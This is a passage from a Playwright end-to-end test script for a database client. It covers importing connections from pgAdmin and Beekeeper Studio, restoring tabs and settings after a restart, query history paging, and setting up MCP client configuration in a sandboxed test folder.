    for (const name of ["Local PG", "Orders TLS", "PG via bastion"]) {
      const duplicate = importer.getByRole("combobox", { name: `What to do with ${name}` });
      if (await duplicate.count()) await duplicate.selectOption({ label: "Import it as a copy" });
      else await list.getByRole("checkbox", { name, exact: true }).check();
    }
    await importer.getByRole("checkbox", { name: "Store the passwords pgAdmin saved in the system keychain" }).waitFor({ state: "detached" });
    await importer.getByRole("textbox", { name: "Put them in" }).fill("pgAdmin");
    await shot("sdb-54-import-pgadmin");
    await importer.getByRole("button", { name: "Import 3 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 3 connections." }).waitFor();
    await shot("sdb-54-import-pgadmin-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    const base = join(userDir, "connections", "pgadmin");
    const files = readdirSync(base, { recursive: true }).map(String).filter((f) => f.endsWith(".toml"));
    assert.equal(files.length, 3, files.join(", "));
    const orders = files.find((f) => f.startsWith("production") && f.includes("orders-tls"));
    assert.ok(orders, files.join(", "));
    const text = readFileSync(join(base, orders), "utf8");
    assert.match(text, /verify-ca/);
    assert.match(text, /Orders of the EU shop/);
    const bastion = files.find((f) => f.startsWith("production") && f.includes("pg-via-bastion"));
    assert.ok(bastion, files.join(", "));
    assert.match(readFileSync(join(base, bastion), "utf8"), /tunnel = "spelaion-127-0-0-1"/);
    assert.ok(files.some((f) => f.startsWith("servers")), files.join(", "));
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  step("import from Beekeeper Studio: the connections a real Beekeeper saved, its folder, SSH tunnel, TLS, colour and a saved password");
  {
    // Beekeeper's data folder, from what a real Beekeeper Studio wrote
    // (crates/spelaion-config/tests/fixtures/beekeeper/README.md): app.db and its .key, with one
    // password encrypted by Beekeeper's own encryptor.
    const fixtures = join(root, "crates/spelaion-config/tests/fixtures/beekeeper");
    const dataDir = join(userDir, "beekeeper-studio");
    mkdirSync(dataDir, { recursive: true });
    const { DatabaseSync } = await import("node:sqlite");
    const db = new DatabaseSync(join(dataDir, "app.db"));
    db.exec(readFileSync(join(fixtures, "beekeeper-6.2.2.sql"), "utf8"));
    const saved = JSON.parse(readFileSync(join(fixtures, "passwords.json"), "utf8"));
    db.prepare("UPDATE saved_connection SET password = ? WHERE name = 'Orders TLS'").run(saved.password);
    db.close();
    copyFileSync(join(fixtures, ".key"), join(dataDir, ".key"));
    await page.evaluate((dir) => (window.__spelaionImportDirs = { beekeeper: dir }), dataDir);
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    await page.getByRole("button", { name: "Import connections from another client…" }).click();
    await page.getByRole("button", { name: "Import from Beekeeper Studio", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from Beekeeper Studio" }).waitFor();
    const list = importer.getByRole("list", { name: "Beekeeper Studio connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    await item("PG via bastion").getByText("SSH spelaion@127.0.0.1:2221").waitFor();
    await item("Orders TLS").locator(".conn-import-detail").filter({ hasText: "TLS verify-full" }).waitFor();
    // Its folder, and the password Beekeeper saved (decrypted as Beekeeper does, never shown).
    await item("Orders TLS").getByText("· Production").waitFor();
    await item("Orders TLS").getByText("password saved", { exact: false }).waitFor();
    // An engine SpelaionDB cannot open: listed, never chosen.
    assert.ok(await list.getByRole("checkbox", { name: "Warehouse", exact: true }).isDisabled());
    await item("Warehouse").getByText("Amazon Redshift is not supported yet", { exact: false }).waitFor();
    // Its colour is listed, not imported (ADR-029).
    await item("Shop MySQL").getByText("setting is not imported", { exact: false }).click();
    await item("Shop MySQL").getByText("Colour: red", { exact: false }).waitFor();
    for (const name of ["Orders TLS", "PG via bastion", "Shop MySQL"]) {
      const duplicate = importer.getByRole("combobox", { name: `What to do with ${name}` });
      if (await duplicate.count()) await duplicate.selectOption({ label: "Import it as a copy" });
      else await list.getByRole("checkbox", { name, exact: true }).check();
    }
    // New connections start ticked: leave Beekeeper's own demo database and the file out.
    for (const name of ["Demo Database", "Shop file"]) {
      const box = list.getByRole("checkbox", { name, exact: true });
      if (await box.isChecked()) await box.uncheck();
    }
    await importer.getByRole("textbox", { name: "Put them in" }).fill("Beekeeper");
    // Never the user's real keychain from the smoke test: the password is asked instead.
    await importer.getByRole("checkbox", { name: "Store the passwords Beekeeper Studio saved in the system keychain" }).uncheck();
    await shot("sdb-55-import-beekeeper");
    await importer.getByRole("button", { name: "Import 3 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 3 connections." }).waitFor();
    await shot("sdb-55-import-beekeeper-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    const base = join(userDir, "connections", "beekeeper");
    const files = readdirSync(base, { recursive: true }).map(String).filter((f) => f.endsWith(".toml"));
    assert.equal(files.length, 3, files.join(", "));
    const orders = files.find((f) => f.startsWith("production") && f.includes("orders-tls"));
    assert.ok(orders, files.join(", "));
    assert.match(readFileSync(join(base, orders), "utf8"), /verify-full/);
    const bastion = files.find((f) => f.startsWith("production") && f.includes("pg-via-bastion"));
    assert.ok(bastion, files.join(", "));
    assert.match(readFileSync(join(base, bastion), "utf8"), /tunnel = "spelaion-127-0-0-1"/);
    const mysql = files.find((f) => f.includes("shop-mysql"));
    assert.ok(mysql, files.join(", "));
    assert.match(readFileSync(join(base, mysql), "utf8"), /read_only = true/);
    for (const file of files) {
      assert.doesNotMatch(readFileSync(join(base, file), "utf8"), /fake-password-123/);
    }
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  // Needs (e2e/steps.mjs): the analytics connection its second console opens.
  step("open tabs survive a restart (ADR-036): a file and two consoles come back with their text, disconnected, and nothing runs", { needs: ["DuckDB: a new database file"] });
  const restartFile = join(userDir, "sql files", "restart.sql");
  mkdirSync(dirname(restartFile), { recursive: true }); // made by the SQL files step, unless run alone
  writeFileSync(restartFile, "select 'restart_file_marker';\n");
  {
    // Only these three tabs: the others are closed first (pinned ones unpinned).
    while (await page.locator(".tabbar .tab .tab-unpin").count() > 0) await page.locator(".tabbar .tab .tab-unpin").first().click();
    await page.keyboard.press("Control+Shift+W");
    for (let i = 0; i < 20 && await page.locator(".tabbar .tab").count() > 0; i++) {
      await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0 || document.querySelector('[role="dialog"] .modal-actions .danger'));
      const danger = page.locator('[role="dialog"] .modal-actions .danger');
      if (await danger.count() > 0) await danger.click();
    }
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
    await newQuery("Shop (SQLite)", "select 'restart_console_marker' as restored;");
    await page.keyboard.press("Control+t");
    await page.locator(".tab-panel:not([hidden]) .cm-content").click();
    await page.keyboard.insertText("-- second console, no connection");
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, restartFile);
    await page.keyboard.press("Control+o");
    await page.locator(".tabbar .tab.active .tab-label", { hasText: "restart.sql" }).waitFor();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    // A tab belongs to its connection's folder (ADR-075, SDB-501, SDB-502). Adding another
    // folder closes nothing. Closing the demo folder keeps its tab on Shop (SQLite) for it and
    // takes it out; a tab on the personal analytics connection, the console without one and the
    // file stay. Adding the demo folder again brings its tab back, in its place.
    await newQuery(/^analytics$/, "select 'personal_tab_marker';");
    const firstLines = async () => {
      const lines = [];
      const tabs = page.locator(".tabbar .tab");
      for (let i = 0; i < await tabs.count(); i++) {
        await tabs.nth(i).click();
        await page.locator(".tabbar .tab.active").nth(0).waitFor();
        lines.push((await page.locator(".tab-panel:not([hidden]) .cm-content").innerText()).split("\n")[0]);
      }
      return lines;
    };
    const shopShown = (expected) => page.waitForFunction((shown) => [...document.querySelectorAll(".connection-row")].some((row) => row.textContent.includes("analytics"))
      && [...document.querySelectorAll(".connection-row")].some((row) => row.textContent.includes("Shop (SQLite)")) === shown, expected);
    const inDemo = ["select 'restart_console_marker' as restored;", "-- second console, no connection", "select 'restart_file_marker';", "select 'personal_tab_marker';"];
    assert.deepEqual(await firstLines(), inDemo);
    const elsewhere = join(userDir, "tabs-elsewhere");
    mkdirSync(elsewhere, { recursive: true });
    await addFolderFromMenu(elsewhere);
    await page.getByRole("group", { name: "Connections of tabs-elsewhere" }).waitFor();
    assert.equal(await page.locator(".tabbar .tab").count(), 4, "adding a folder closes no tab");
    await closeFolderFromMenu("demo");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 3);
    await shopShown(false);
    assert.deepEqual(await firstLines(), inDemo.slice(1));
    await shot("sdb-501-personal-tabs-in-another-folder");
    await addFolderFromMenu(demo);
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 4);
    await shopShown(true);
    assert.deepEqual(await firstLines(), inDemo);
    // Back to the demo folder alone.
    await closeFolderFromMenu("tabs-elsewhere");
    await page.waitForFunction(() => document.querySelectorAll(".folder-group").length === 0);
    assert.equal(await page.locator(".tabbar .tab").count(), 4);
    // Back to the three tabs this step keeps: the personal one closes, the file is shown.
    await page.locator(".tabbar .tab").nth(3).click();
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 3);
    await page.locator(".tabbar .tab", { hasText: "restart.sql" }).click();
    await page.locator(".tabbar .tab.active .tab-label", { hasText: "restart.sql" }).waitFor();
    // An unsaved change: it comes back unsaved.
    await page.locator(".tab-panel:not([hidden]) .cm-content").click();
    await page.keyboard.press("Control+End");
    await page.keyboard.insertText("-- unsaved line");
    await page.locator(".tabbar .tab.active .tab-unsaved").waitFor();
    assert.equal(await page.locator(".tabbar .tab").count(), 3);
    // The core writes the tabs at most 1.25 s after a change; the app is then killed (as a
    // crash would) unless it closes cleanly below.
    await page.waitForTimeout(2_000);
  }
  // Needs (e2e/steps.mjs): the system theme the settings step read, Shop's history off, Docker PG (edited) and the restored tabs.
  step("history, theme and per-connection preference survive an app restart", { needs: ["settings: a dialog over the tabs", "history disabled: successful and failed SQL leave no entries", "edit a connection: same file, comments of the form kept", "open tabs survive a restart"] });
  if (process.env.SPELAION_TEST_K8S && process.platform === "win32") {
    // Closing the tabs above closed the Kubernetes session, and its kubectl with it. The
    // connection is opened again in the explorer (no tab, so the three tabs stay the only
    // ones), so the app below is closed with a port-forward running.
    await page.locator('.connection-row:has-text("PG in Kubernetes") .twisty').click();
    const asked = page.getByRole("dialog").getByText("Password for PG in Kubernetes");
    const schema = page.getByRole("button", { name: "Expand or collapse schema public" });
    await asked.or(schema).first().waitFor();
    if (await asked.isVisible()) {
      await page.getByLabel("Password", { exact: true }).fill("spelaion");
      await page.getByRole("button", { name: "Connect", exact: true }).click();
    }
    await schema.waitFor();
    assert.equal(await page.locator(".tabbar .tab").count(), 3);
  }
  await setLanguage("es");
  await setTheme("dark", "dark");
  await browser.close();
  if (process.env.SPELAION_TEST_K8S && process.platform === "win32") {
    // The Kubernetes connection is open in the explorer: closing the app stops its kubectl.
    assert.ok(testKubectls().length > 0, "the port-forward is running");
    await closeApp();
    assert.deepEqual(testKubectls(), [], "kubectl outlived the app");
  } else {
    await stopApp();
  }
  // While the app is closed, the repository changes as a `git pull` would (ADR-022).
  writeFileSync(shopFile, shopOriginal.replace("max_rows = 100", "max_rows = 50"));
  // And a personal connection whose file is a variable each person fills in (ADR-022).
  mkdirSync(join(userDir, "connections"), { recursive: true });
  writeFileSync(
    join(userDir, "connections", "vars-demo.toml"),
    'schema_version = 1\nname = "Personal vars"\nengine = "sqlite"\ndatabase = "${user.demo_db}"\n',
  );
  app = startApp();
  browser = await connect();
  page = await appPage();
  page.setDefaultTimeout(30_000);
  await page.getByRole("button", { name: "Configuración", exact: true }).waitFor();
  assert.equal(await page.locator("html").getAttribute("lang"), "es");
  {
    // The three tabs are back, in order, with their text; disconnected, without results.
    const tabs = page.locator(".tabbar .tab");
    await tabs.nth(2).waitFor();
    assert.equal(await tabs.count(), 3);
    const labels = await page.locator(".tabbar .tab .tab-label").allInnerTexts();
    assert.equal(labels[2], "restart.sql");
    // Each tab shown in turn (an editor only draws its lines while it is shown).
    const texts = [];
    for (let i = 0; i < 3; i++) {
      await tabs.nth(i).locator(".tab-label").click();
      texts.push((await page.locator(".tab-panel:not([hidden]) .cm-line").evaluateAll((lines) => lines.map((l) => l.textContent))).join("\n"));
    }
    assert.deepEqual(texts, [
      "select 'restart_console_marker' as restored;",
      "-- second console, no connection",
      "select 'restart_file_marker';\n-- unsaved line",
    ]);
    assert.equal(await page.locator(".tabbar .tab.active .tab-label").innerText(), "restart.sql");
    await page.locator(".tabbar .tab.active .tab-unsaved").waitFor();
    assert.equal(await page.locator('.tabbar .tab[data-status="disconnected"]').count(), 3);
    assert.equal(await page.locator(".tab-panel").first().locator("select").first().evaluate((el) => el.selectedOptions[0].text), "Shop (SQLite) (sqlite)");
    await page.waitForTimeout(500);
    assert.equal(await page.locator(".tab-panel .grid-host").count(), 0, "a restored tab runs nothing");
    assert.equal(await page.locator(".tabbar .tab-running, .tabbar .tab .dot-connected").count(), 0);
    assert.ok(!readFileSync(restartFile, "utf8").includes("unsaved line"), "nothing was saved on its own");
    await shot("10b-tabs-restored");
  }
  assert.equal(await page.locator("html").getAttribute("data-theme"), "dark");
  assert.equal(await savedLanguage(), "es");
  await setLanguage("en");
  await setTheme("system", systemTheme);
  await page.getByText("Shop (SQLite)", { exact: true }).waitFor();
  await page.locator(".connection-row", { hasText: "Docker PG (edited)" }).waitFor();
  assert.equal(await page.locator(".connection-row", { hasText: "Shop copy" }).count(), 0);
  assert.equal(await historySaving("Shop (SQLite)"), false);
  // Needs (e2e/steps.mjs): after the restart, with the export choices table data made before it.
  step("a repository connection changed since it was trusted is shown before it is used", { needs: ["ER diagram: read from the", "history, theme and per-connection preference survive an app restart", "table data: pages, WHERE and ORDER BY"] });
  // A new query on a connection connects as it opens: the change is shown then, before
  // anything of the connection is used. Until it is accepted the tab is not connected and
  // nothing has run in it.
  await page.locator('.connection-row:has-text("Shop (SQLite)") > .label').dblclick();
  panel = page.locator(".tab-panel:not([hidden])");
  const change = page.getByRole("dialog", { name: "This changed since you trusted the repository" });
  await change.locator("tr", { hasText: "mcp.max_rows" }).filter({ hasText: "100" }).filter({ hasText: "50" }).waitFor();
  await change.getByText("the connection shop", { exact: false }).waitFor();
  assert.equal(await panel.locator(".status-connected").count(), 0, "the connection is not used before its change is accepted");
  assert.equal(await panel.locator(".grid-host").count(), 0);
  await shot("10a-repository-change");
  await change.getByRole("button", { name: "Accept the change" }).click();
  await change.waitFor({ state: "detached" });
  await panel.locator(".status-connected").waitFor();
  // SDB-219: the ER diagram saved before the restart opens again the same from the palette,
  // over the catalog read again, then it is deleted and this console is shown again.
  if (savedDiagramMarks) {
    const consoleLabel = (await page.locator(".tabbar .tab.active .tab-label").innerText()).trim();
    await page.keyboard.press("Control+Shift+P");
    const palette = page.getByRole("dialog", { name: "Command palette" });
    await palette.getByRole("combobox").fill("Orders diagram");
    await palette.locator(".palette-item", { hasText: "Saved ER diagram" }).first().click();
    await page.locator(".tabbar .tab.active", { hasText: "Orders diagram" }).waitFor();
    const diagramCanvas = page.locator(".tab-panel:not([hidden]) .er-canvas");
    await diagramCanvas.locator(".er-note", { hasText: "Orders are never deleted." }).waitFor({ timeout: 60_000 });
    await diagramCanvas.locator(".er-group-frame", { hasText: "Sales" }).waitFor();
    assert.deepEqual({
      customer: await diagramCanvas.locator(".er-node:not(.focus)").getAttribute("transform"),
      note: await diagramCanvas.locator(".er-note").getAttribute("transform"),
      group: await diagramCanvas.locator(".er-group-frame").getAttribute("transform"),
    }, savedDiagramMarks, "the saved diagram opens again the same after a restart");
    await shot("sdb-219-after-restart");
    const diagramView = page.locator(".tab-panel:not([hidden]) .er-view");
    await diagramView.getByRole("button", { name: "More diagram actions" }).click();
    await page.getByRole("menuitem", { name: "Delete saved diagram…" }).click();
    const confirmDelete = page.getByRole("dialog", { name: "Delete saved diagram?" });
    await confirmDelete.getByText('"Orders diagram" is deleted from this computer', { exact: false }).waitFor();
    await confirmDelete.getByRole("button", { name: "Delete diagram" }).click();
    await diagramView.locator(".er-status", { hasText: "Deleted the saved diagram Orders diagram" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab", { hasText: "Orders diagram" }).waitFor({ state: "detached" });
    await page.locator(".tabbar .tab .tab-label").filter({ hasText: new RegExp(`^${consoleLabel}$`) }).click();
    await panel.locator(".status-connected").waitFor();
  }
  // History saving is still off for this connection: this first run is not recorded.
  await panel.locator(".cm-content").click();
  await page.keyboard.insertText("select 'history_resumed_marker' as resumed;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // The export dialog opens with the choices of the last export before the restart (SDB-66).
  {
    await panel.locator(".export-button").getByRole("button", { name: "Export…" }).click();
    const dialog = page.getByRole("dialog", { name: "Export result" });
    await dialog.getByRole("radiogroup", { name: "Format" }).waitFor();
    assert.equal(await exportFormat(dialog), "sqlInsert");
    assert.equal(await dialog.getByLabel("Rows per INSERT").inputValue(), "100");
    assert.equal(await dialog.getByRole("combobox", { name: /^Keywords/ }).inputValue(), "lower");
    await dialog.locator(".export-file summary").click();
    assert.ok(await dialog.getByRole("checkbox", { name: "Compress with gzip" }).isChecked());
    assert.equal(await dialog.locator('input[name="export-name-pattern"]').inputValue(), "workbook_{date}");
    await chooseExportFormat(dialog, "csv");
    assert.equal(await dialog.getByRole("combobox", { name: /^Delimiter/ }).inputValue(), "|");
    assert.equal(await dialog.getByRole("checkbox", { name: "Column names as the first row" }).isChecked(), false);
    assert.equal(await dialog.getByLabel("NULL as", { exact: true }).inputValue(), "(null)");
    assert.equal(await dialog.getByRole("combobox", { name: /^Encoding/ }).inputValue(), "windows1252");
    assert.equal(await dialog.getByRole("checkbox", { name: /^Escape formulas/ }).isChecked(), false);
    await shot("sdb-66-export-defaults-restored");
    await dialog.getByRole("button", { name: "Cancel", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
  }
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  history = page.getByRole("complementary", { name: "Query history", exact: true });
  await history.getByRole("textbox", { name: "Search query history" }).fill("round");
  await waitForHistoryCount(1);
  await history.locator(".history-sql", { hasText: "group by c.country" }).waitFor();
  await history.getByRole("textbox", { name: "Search query history" }).fill("private");
  await history.getByText("No matching queries.", { exact: true }).waitFor();
  await page.getByRole("button", { name: "Close query history" }).click();
  await setHistorySaving("Shop (SQLite)", true);
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  await history.getByRole("textbox", { name: "Search query history" }).fill("history_resumed_marker");
  await waitForHistoryCount(1);
  await history.locator(".history-sql", { hasText: "history_resumed_marker" }).waitFor();
  await shot("10-history-persisted");

  // Needs (e2e/steps.mjs): closes the history panel the step before left open.
  step("history: cancelled queries translate without changing database errors", { needs: ["a repository connection changed since it was trusted is shown before it is used"] });
  await page.getByRole("button", { name: "Close query history" }).click();
  panel = await newQuery("Shop (SQLite)", "with recursive cancel_history_marker(x) as (select 1 union all select x + 1 from cancel_history_marker where x < 100000000) select x from cancel_history_marker;");
  await run(panel);
  await panel.locator(".grid-host").waitFor();
  // Rows keep streaming in while Cancel is clicked: redrawing on every batch used to keep the
  // window too busy to take the click (the core now thins the row counts to a few a second).
  await panel.getByRole("button", { name: "Cancel", exact: true }).click();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  await history.getByRole("textbox", { name: "Search query history" }).fill("cancel_history_marker");
  await waitForHistoryCount(1);
  await history.getByText("Error details", { exact: true }).click();
  await history.locator(".history-error", { hasText: "Query cancelled" }).waitFor();
  await setLanguage("es");
  await page.locator("#query-history .history-error", { hasText: "Consulta cancelada" }).waitFor();
  await setLanguage("en");

  // Needs (e2e/steps.mjs): on the Shop tab, and the history panel, the step before left.
  step("history: load older queries in bounded pages", { needs: ["history: cancelled queries translate without changing database errors"] });
  await page.getByRole("button", { name: "Close query history" }).click();
  await replaceQuery(panel, Array.from({ length: 105 }, (_, i) => `select ${i} as history_page_marker;`).join("\n"));
  await run(panel);
  // Run's old button remains visible while async preflight runs. Wait for this script's
  // completion summary before taking the history snapshot: new entries reset its anchor.
  await panel.locator(".statusline", { hasText: "105 OK, 0 failed, 0 not run" }).waitFor();
  await panel.locator(".editor-action-run[data-run-target]").waitFor();
  await page.getByRole("button", { name: "Query history", exact: true }).click();
  await history.getByRole("textbox", { name: "Search query history" }).fill("history_page_marker");
  // Newest first: page 1 is statements 104 to 55, page 2 is 54 to 5 and page 3 is 4 to 0.
  const pageStatements = await waitForHistoryPage("history_page_marker", 104, 55);
  assert.ok(await history.getByRole("button", { name: "Previous", exact: true }).isDisabled());
  for (const [number, first, last] of [[2, 54, 5], [3, 4, 0]]) {
    await history.getByRole("button", { name: "Next", exact: true }).click();
    await history.getByText(`Page ${number}`, { exact: true }).waitFor();
    pageStatements.push(...await waitForHistoryPage("history_page_marker", first, last));
  }
  assert.equal(pageStatements.length, 105);
  assert.equal(new Set(pageStatements).size, 105);
  assert.ok(await history.getByRole("button", { name: "Next", exact: true }).isDisabled());
  await history.getByRole("button", { name: "Previous", exact: true }).click();
  await history.getByText("Page 2", { exact: true }).waitFor();
  assert.deepEqual(await waitForHistoryPage("history_page_marker", 54, 5), pageStatements.slice(50, 100));
  await shot("11-history-pages");

  // Needs (e2e/steps.mjs): Personal vars comes from the restart step; the history panel from the step before.
  step("personal variables a connection needs are asked once and saved in user.toml", { needs: ["history, theme and per-connection preference survive an app restart", "history: load older queries in bounded pages"] });
  await page.getByRole("button", { name: "Close query history" }).click();
  // A new query on a connection connects as it opens: its personal values are asked then,
  // before it can connect.
  await page.locator('.connection-row:has-text("Personal vars") > .label').dblclick();
  const varsPanel = page.locator(".tab-panel:not([hidden])");
  const variables = page.getByRole("dialog", { name: "This connection needs some personal values" });
  await variables.getByText("${user.demo_db}", { exact: true }).waitFor();
  assert.equal(await varsPanel.locator(".status-connected").count(), 0, "not connected before its values are given");
  await shot("11a-personal-variables");
  await variables.getByLabel("demo_db", { exact: true }).fill(join(demo, "data", "shop.db").replaceAll("\\", "/"));
  await variables.getByRole("button", { name: "Save and connect" }).click();
  await variables.waitFor({ state: "detached" });
  await varsPanel.locator(".status-connected").waitFor();
  await varsPanel.locator(".cm-content").click();
  await page.keyboard.insertText("select count(*) as n from product;");
  await run(varsPanel);
  await varsPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.match(readFileSync(join(userDir, "user.toml"), "utf8"), /demo_db = ".*shop\.db"/);

  step("MCP server page: a client is set up only after its change is shown, with a backup");
  // Every client file lives under this run's own folder (SPELAION_MCP_CLIENTS_HOME), and the
  // command written is a stand-in (SPELAION_CLI): the user's real files are never touched.
  const desktopFile = join(clientsHome, "AppData", "Roaming", "Claude", "claude_desktop_config.json");
  if (process.platform === "win32") {
    mkdirSync(dirname(desktopFile), { recursive: true });
    writeFileSync(desktopFile, '{\n  "globalShortcut": "",\n  "mcpServers": {\n    "other": { "command": "other-server" }\n  }\n}\n');
  }
  await page.getByRole("button", { name: "MCP server", exact: true }).click();
  const mcp = page.locator(".mcp-page");
  await mcp.getByRole("heading", { name: "MCP server", level: 1 }).waitFor();
  // A full page (ADR-100, SDB-584): a header with the title and one sentence, the sections as a
  // segmented control (a radio group, no tabs), and --line panels without shadow, each with a
  // 40px header. Drawn in both themes for review.
  const sections = mcp.getByRole("radiogroup", { name: "MCP server sections" });
  await sections.getByRole("radio", { name: "Configuration", exact: true, checked: true }).waitFor();
  assert.deepEqual(await sections.getByRole("radio").allTextContents(), ["Configuration", "Activity", "Security"]);
  assert.equal(await mcp.getByRole("tablist").count(), 0, "the sections are no longer tabs");
  assert.equal(await mcp.locator(".page-header h1 + .page-description").count(), 1);
  const panelLook = await mcp.locator(".page-panel").first().evaluate((panel) => ({
    shadow: getComputedStyle(panel).boxShadow,
    border: getComputedStyle(panel).borderTopStyle,
    header: panel.querySelector(":scope > .page-panel-header").getBoundingClientRect().height,
  }));
  assert.equal(panelLook.shadow, "none");
  assert.equal(panelLook.border, "solid");
  assert.ok(Math.abs(panelLook.header - 40) < 1.5, `a panel's header is ${panelLook.header}px tall`);
  await mcp.locator(".mcp-client-list .mcp-client-row").first().waitFor();
  await setTheme("light", "light");
  await shot("sdb-584-mcp-page-light");
  await setTheme("dark", "dark");
  await shot("sdb-584-mcp-page-dark");
  await setTheme("light", "light");
  await mcp.locator(".mcp-cli code", { hasText: fakeCli }).waitFor();
  const clientCards = mcp.getByRole("list", { name: "AI clients" }).getByRole("group");
  await clientCards.first().waitFor();
  assert.equal(await clientCards.count(), 6);
  for (const path of await mcp.locator(".mcp-client-path").allTextContents()) {
    assert.ok(path.startsWith(clientsHome), `${path} is outside the run's folder`);
  }
  await shot("mcp-configuration");
  if (process.platform === "win32") {
    const desktop = clientCards.filter({ hasText: "Claude Desktop" });
    await desktop.locator(".mcp-state", { hasText: "Not set up" }).waitFor();
    await desktop.getByRole("button", { name: "Install configuration" }).click();
    const install = page.getByRole("dialog", { name: "Set up Claude Desktop" });
    await install.getByText("Only SpelaionDB's entry changes in:").waitFor();
    await install.locator(".diff-added", { hasText: '"spelaiondb": {' }).waitFor();
    assert.equal(await install.locator(".diff-removed", { hasText: "globalShortcut" }).count(), 0);
    await shot("mcp-install-diff");
    // Cancel writes nothing.
    await install.getByRole("button", { name: "Cancel" }).click();
    await install.waitFor({ state: "detached" });
    assert.ok(!readFileSync(desktopFile, "utf8").includes("spelaiondb"));
    await desktop.getByRole("button", { name: "Install configuration" }).click();
    await install.getByRole("button", { name: "Write the file" }).click();
    await install.waitFor({ state: "detached" });
    await mcp.getByRole("status").filter({ hasText: "Claude Desktop is set up" }).waitFor();
    await desktop.locator(".mcp-state", { hasText: /^Set up$/ }).waitFor();
    assert.equal(await desktop.getByRole("button", { name: "Install configuration" }).isDisabled(), true);
    const written = JSON.parse(readFileSync(desktopFile, "utf8"));
    assert.equal(written.mcpServers.spelaiondb.command, fakeCli);
    assert.deepEqual(written.mcpServers.spelaiondb.args, ["mcp"]);
    assert.equal(written.mcpServers.other.command, "other-server");
    assert.equal(written.globalShortcut, "");
    assert.ok(
      readdirSync(dirname(desktopFile)).some((name) => name.startsWith("claude_desktop_config.json.spelaion-backup-")),
      "a backup of the previous file is kept",
    );
  }
  // A client without a file: it is created with only our server.
  const cursor = clientCards.filter({ hasText: "Cursor" });
  await cursor.getByRole("button", { name: "Install configuration" }).click();
  const cursorInstall = page.getByRole("dialog", { name: "Set up Cursor" });
  await cursorInstall.getByText("This file will be created:").waitFor();
  await cursorInstall.getByRole("button", { name: "Write the file" }).click();
  await cursorInstall.waitFor({ state: "detached" });
  await cursor.locator(".mcp-state", { hasText: /^Set up$/ }).waitFor();
  assert.deepEqual(JSON.parse(readFileSync(join(clientsHome, ".cursor", "mcp.json"), "utf8")), {
    mcpServers: { spelaiondb: { command: fakeCli, args: ["mcp"] } },
  });
  // The manual configuration of the selected client, and Claude Code's command.
  await clientCards.filter({ hasText: "Codex" }).getByRole("button", { name: "Codex", exact: true }).click();
  await mcp.getByRole("complementary", { name: "Manual configuration for Codex" }).getByText("[mcp_servers.spelaiondb]").waitFor();
  await clientCards.filter({ hasText: "Claude Code" }).getByRole("button", { name: "Claude Code", exact: true }).click();
  await mcp.getByLabel("claude mcp add command").getByText("claude mcp add --scope user spelaiondb --", { exact: false }).waitFor();
  assert.ok(!existsSync(join(clientsHome, ".claude.json")), "nothing is written without a click");

  step("MCP server page, Security: default tool output and read-only mode for every agent");
  await mcp.getByRole("radio", { name: "Security", exact: true }).click();
  const shopAccess = mcp.locator('tr[data-connection="shop"]');
  await shopAccess.getByText("The connection does not let agents write.").waitFor();
  await mcp.getByRole("radio", { name: /TOON/ }).check();
  await mcp.getByRole("switch", { name: "Every agent is read-only" }).check();
  await shopAccess.getByText("Read-only mode is on.").waitFor();
  await shot("mcp-security");
  // Both are kept: leave the page and come back.
  await page.getByRole("button", { name: "Connections", exact: true }).click();
  await mcp.waitFor({ state: "detached" });
  await page.getByRole("button", { name: "MCP server", exact: true }).click();
  await mcp.getByRole("radio", { name: "Security", exact: true }).click();
  await mcp.getByRole("switch", { name: "Every agent is read-only" }).and(page.locator(":checked")).waitFor();
  await mcp.getByRole("radio", { name: /TOON/ }).and(page.locator(":checked")).waitFor();
  await mcp.getByRole("switch", { name: "Every agent is read-only" }).uncheck();
  await shopAccess.getByText("The connection does not let agents write.").waitFor();
  await page.getByRole("button", { name: "Connections", exact: true }).click();
  await mcp.waitFor({ state: "detached" });

  step("MCP server page, Security: a function added in the connection form shows in the connection's row (SDB-494)");
  {
    // From the Connections page, wherever the app is: run alone, it opens on the MCP server
    // page. Clicking the button when it is already pressed would close the sidebar.
    const connectionsButton = page
      .getByRole("navigation", { name: "Activity bar" })
      .getByRole("button", { name: "Connections", exact: true });
    if ((await connectionsButton.getAttribute("aria-pressed")) !== "true") await connectionsButton.click();
    await mcp.waitFor({ state: "detached" });
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    const form = page.locator(".modal.wizard");
    await form.locator(".engine-card", { hasText: "SQLite" }).click();
    await form.getByLabel("Name", { exact: true }).fill("Agent functions");
    await form.getByLabel("File", { exact: true }).fill(join(demo, "data", "shop.db"));
    await form.getByRole("tab", { name: "Options" }).click();
    await form.getByRole("radio", { name: "Personal", exact: true }).check();
    await form.getByRole("checkbox", { name: "Expose to AI agents" }).check();
    const functions = form.getByLabel("Functions agents may call", { exact: true });
    // One entry per line; the core says why an entry cannot be saved, beside it.
    await functions.fill("st_*\n*");
